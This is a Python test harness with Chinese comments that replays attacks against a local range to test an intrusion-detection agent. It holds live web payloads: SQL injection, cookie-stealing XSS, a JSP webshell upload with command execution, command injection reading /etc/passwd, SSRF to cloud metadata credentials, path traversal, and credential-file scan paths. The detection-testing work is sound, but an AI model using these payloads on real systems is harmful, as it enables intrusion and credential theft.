"""攻击回放：模拟一整套真实入侵动作，验证智能体的检测与响应。

安全声明：所有请求只发往 127.0.0.1 的靶场服务；攻击源 IP 使用 RFC 5737
文档保留地址段（192.0.2.0/24、198.51.100.0/24、203.0.113.0/24），不会影响任何真实主机。
"""
from __future__ import annotations

import http.client
import os
import socket
import struct
import time
from typing import Any, Callable, Dict, List, Optional, Tuple

UA_SCANNER = "Mozilla/5.0 (compatible; Nuclei/3.1; +https://projectdiscovery.io)"
UA_SQLMAP = "sqlmap/1.7.2#stable (https://sqlmap.org)"
UA_BROWSER = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/125.0 Safari/537.36")
UA_MONITOR = "InternalMonitor/2.0 (+health-check)"

# 文档保留地址，不指向任何真实主机
IP_RECON = "203.0.113.10"
IP_SQLI = "203.0.113.11"
IP_XSS = "198.51.100.20"
IP_BRUTE = "198.51.100.30"
IP_WEBSHELL = "203.0.113.40"
IP_CMD = "203.0.113.50"
IP_SSRF = "198.51.100.60"
IP_TRAVERSAL = "198.51.100.70"
IP_PORTSCAN = "192.0.2.80"
IP_BENIGN = "192.0.2.5"
IP_MONITOR = "10.20.30.40"

DIR_SCAN_PATHS = [
    "/admin", "/admin/login", "/wp-admin", "/wp-login.php", "/phpmyadmin", "/pma",
    "/.env", "/.git/config", "/.svn/entries", "/.aws/credentials", "/web.config",
    "/backup.zip", "/dump.sql", "/db.sql", "/phpinfo.php", "/actuator/env",
    "/actuator/heapdump", "/server-status", "/manager/html", "/console",
    "/solr/", "/jenkins/", "/druid/", "/nacos/", "/swagger-ui.html",
    "/cgi-bin/test", "/boaform/admin", "/.well-known/security.txt", "/robots.txt",
]


class Attacker:
    def __init__(self, host: str = "127.0.0.1", port: int = 8099,
                 scan_ports: Optional[List[int]] = None):
        self.host = host
        self.port = port
        self.scan_ports = scan_ports or [8101, 8102, 8103, 8104, 8105, 8106, 8107, 8108]
        self.sent = 0

    # ------------------------------------------------------------------ 基础请求
    def _req(self, method: str, path: str, body: Optional[str] = None,
             ip: str = IP_BENIGN, ua: str = UA_BROWSER,
             extra: Optional[Dict[str, str]] = None) -> Tuple[int, str]:
        try:
            path.encode("ascii")
        except UnicodeEncodeError:
            from urllib.parse import quote

            path = quote(path, safe="/?&=%:+-._~")
        conn = http.client.HTTPConnection(self.host, self.port, timeout=8)
        headers = {"Host": f"{self.host}:{self.port}", "User-Agent": ua,
                   "X-Forwarded-For": ip, "Accept": "*/*"}
        if body is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            headers["Content-Length"] = str(len(body.encode("utf-8")))
        if extra:
            headers.update(extra)
        try:
            conn.request(method, path, body=body, headers=headers)
            resp = conn.getresponse()
            data = resp.read().decode("utf-8", "replace")
            self.sent += 1
            return resp.status, data
        except (OSError, http.client.HTTPException) as exc:
            return 0, str(exc)
        finally:
            conn.close()

    def get(self, path: str, ip: str = IP_BENIGN, ua: str = UA_BROWSER) -> int:
        return self._req("GET", path, ip=ip, ua=ua)[0]

    def post(self, path: str, body: str, ip: str = IP_BENIGN, ua: str = UA_BROWSER) -> int:
        return self._req("POST", path, body=body, ip=ip, ua=ua)[0]

    # ------------------------------------------------------------------ 场景
    def benign_browsing(self) -> Dict[str, Any]:
        """正常用户浏览，不应产生高危告警。"""
        for p in ["/", "/product?id=1", "/product?id=2", "/search?q=手机",
                  "/search?q=耳机", "/health", "/product?id=3"]:
            self.get(p, ip=IP_BENIGN)
            time.sleep(0.02)
        return {"name": "正常浏览", "source_ip": IP_BENIGN, "requests": 7,
                "expect": "不产生高危事件单"}

    def internal_monitor(self) -> Dict[str, Any]:
        """内部监控探针：高频但合规，应被判为低危/误报而不是封禁。"""
        for _ in range(40):
            self.get("/health", ip=IP_MONITOR, ua=UA_MONITOR)
        return {"name": "内部监控探针", "source_ip": IP_MONITOR, "requests": 40,
                "expect": "低危，不应自动封禁"}

    def dir_scan(self) -> Dict[str, Any]:
        for p in DIR_SCAN_PATHS:
            self.get(p, ip=IP_RECON, ua=UA_SCANNER)
            time.sleep(0.01)
        return {"name": "目录与敏感文件扫描", "source_ip": IP_RECON,
                "requests": len(DIR_SCAN_PATHS), "expect": "命中扫描类规则 + 404 占比异常"}

    def sqli(self) -> Dict[str, Any]:
        payloads = [
            "/product?id=1",
            "/product?id=1'",
            "/product?id=1%27%20OR%20%271%27=%271",
            "/product?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
            "/product?id=1%20AND%20SLEEP(5)",
            "/product?id=1%20UNION%20SELECT%20table_name%20FROM%20information_schema.tables",
            "/search?q=1'%20AND%20extractvalue(1,concat(0x7e,version()))",
            "/product?id=-1%20UNION%20ALL%20SELECT%20NULL,NULL,NULL",
        ]
        for p in payloads:
            self.get(p, ip=IP_SQLI, ua=UA_SQLMAP)
            time.sleep(0.02)
        return {"name": "SQL 注入", "source_ip": IP_SQLI, "requests": len(payloads),
                "expect": "高危，攻击链：初始访问"}

    def xss(self) -> Dict[str, Any]:
        payloads = [
            "/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
            "/search?q=%3Cimg%20src=x%20onerror=alert(document.cookie)%3E",
            "/search?q=javascript:alert(1)",
            "/search?q=%3Csvg/onload=alert(1)%3E",
        ]
        for p in payloads:
            self.get(p, ip=IP_XSS)
            time.sleep(0.02)
        return {"name": "跨站脚本", "source_ip": IP_XSS, "requests": len(payloads),
                "expect": "中危，攻击链：初始访问"}

    def brute_force(self) -> Dict[str, Any]:
        users = ["admin", "administrator", "root", "test", "sa", "admin", "root", "admin"]
        n = 0
        for u in users:
            self.post("/login", f"user={u}&password=wrong{n}", ip=IP_BRUTE)
            n += 1
            time.sleep(0.02)
        # 最后一次猜中，触发"撞库成功"
        self.post("/login", "user=demo&password=correct-horse", ip=IP_BRUTE)
        return {"name": "暴力破解并撞库成功", "source_ip": IP_BRUTE, "requests": n + 1,
                "expect": "暴力破解 + 疑似撞库成功，应封禁"}

    def webshell(self) -> Dict[str, Any]:
        shell = ("<%@ page import=\"java.io.*\" %>\n"
                 "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>\n")
        self.post("/upload?filename=shell.jsp", shell, ip=IP_WEBSHELL, ua=UA_SCANNER)
        time.sleep(0.4)
        self.get("/uploads/shell.jsp?cmd=whoami", ip=IP_WEBSHELL, ua=UA_SCANNER)
        self.get("/uploads/shell.jsp?cmd=cat+/etc/passwd", ip=IP_WEBSHELL, ua=UA_SCANNER)
        return {"name": "上传并访问 Webshell", "source_ip": IP_WEBSHELL, "requests": 3,
                "expect": "严重，跨源关联：文件落地挂到上传 IP"}

    def cmd_injection(self) -> Dict[str, Any]:
        payloads = [
            "/ping?host=127.0.0.1;cat%20/etc/passwd",
            "/ping?host=127.0.0.1%20%26%26%20whoami",
            "/ping?host=%60id%60",
            "/ping?host=127.0.0.1|whoami",
        ]
        for p in payloads:
            self.get(p, ip=IP_CMD)
            time.sleep(0.02)
        return {"name": "命令注入", "source_ip": IP_CMD, "requests": len(payloads),
                "expect": "严重，攻击链：初始访问 → 执行"}

    def ssrf(self) -> Dict[str, Any]:
        payloads = [
            "/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/",
            "/api/fetch?url=http://metadata.google.internal/computeMetadata/v1/",
            "/api/fetch?url=file:///etc/passwd",
        ]
        for p in payloads:
            self.get(p, ip=IP_SSRF)
            time.sleep(0.02)
        return {"name": "SSRF 探测云元数据", "source_ip": IP_SSRF, "requests": len(payloads),
                "expect": "高危，攻击链：初始访问 → 凭据访问"}

    def path_traversal(self) -> Dict[str, Any]:
        payloads = [
            "/download?file=../../../../etc/passwd",
            "/download?file=..%2f..%2f..%2f..%2fetc%2fshadow",
            "/download?file=C:\\Windows\\win.ini",
        ]
        for p in payloads:
            self.get(p, ip=IP_TRAVERSAL)
            time.sleep(0.02)
        return {"name": "目录遍历读取系统文件", "source_ip": IP_TRAVERSAL,
                "requests": len(payloads), "expect": "高危"}

    def port_scan(self) -> Dict[str, Any]:
        """对靶场开放端口做连接扫描，保持连接让连接表能观测到。"""
        ports = list(self.scan_ports) + [self.port, 9000, 9001]
        sockets = []
        opened = 0
        for p in ports:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            try:
                s.connect((self.host, p))
                opened += 1
                sockets.append(s)
            except OSError:
                s.close()
        time.sleep(1.2)  # 保持连接，等采集器轮询
        for s in sockets:
            try:
                s.close()
            except OSError:
                pass
        return {"name": "端口扫描", "source_ip": IP_PORTSCAN, "requests": len(ports),
                "expect": "端口扫描异常（连接表可见）", "opened": opened}

    # ------------------------------------------------------------------ 编排
    def run_all(self, delay: float = 0.3, log: Optional[Callable[[str], None]] = None) -> List[Dict[str, Any]]:
        scenarios = [
            self.benign_browsing, self.internal_monitor, self.dir_scan, self.sqli,
            self.xss, self.brute_force, self.webshell, self.cmd_injection,
            self.ssrf, self.path_traversal, self.port_scan,
        ]
        results = []
        for fn in scenarios:
            r = fn()
            results.append(r)
            if log:
                log(f"  ▶ {r['name']:<24} 源 {r['source_ip']:<15} {r['requests']} 请求")
            time.sleep(delay)
        return results


# ---------------------------------------------------------------- 离线 pcap 合成

def synth_pcap(path: str, src_ip: str = "192.0.2.80", dst_ip: str = "127.0.0.1",
               ports: Optional[List[int]] = None, base_ts: Optional[float] = None) -> str:
    """合成一个端口扫描的 pcap 文件，用于验证离线解析能力。"""
    ports = ports or [22, 80, 443, 3306, 3389, 6379, 8080, 9200, 27017, 445]
    base_ts = base_ts or time.time()
    os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)

    def ipv4(src: str, dst: str, total_len: int) -> bytes:
        return struct.pack(
            "!BBHHHBBH4s4s",
            0x45, 0, total_len, 0x1234, 0, 64, 6, 0,
            socket.inet_aton(src), socket.inet_aton(dst),
        )

    def tcp(sport: int, dport: int, flags: int) -> bytes:
        return struct.pack("!HHIIBBHHH", sport, dport, 1000, 0, 5 << 4, flags, 65535, 0, 0)

    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, p in enumerate(ports):
            ts = base_ts + i * 0.05
            payload = ipv4(src_ip, dst_ip, 40) + tcp(40000 + i, p, 0x02)  # SYN
            frame = b"\x00\x11\x22\x33\x44\x55" + b"\x66\x77\x88\x99\xaa\xbb" + b"\x08\x00" + payload
            f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1_000_000), len(frame), len(frame)))
            f.write(frame)
    return path


__all__ = ["Attacker", "synth_pcap", "DIR_SCAN_PATHS"]
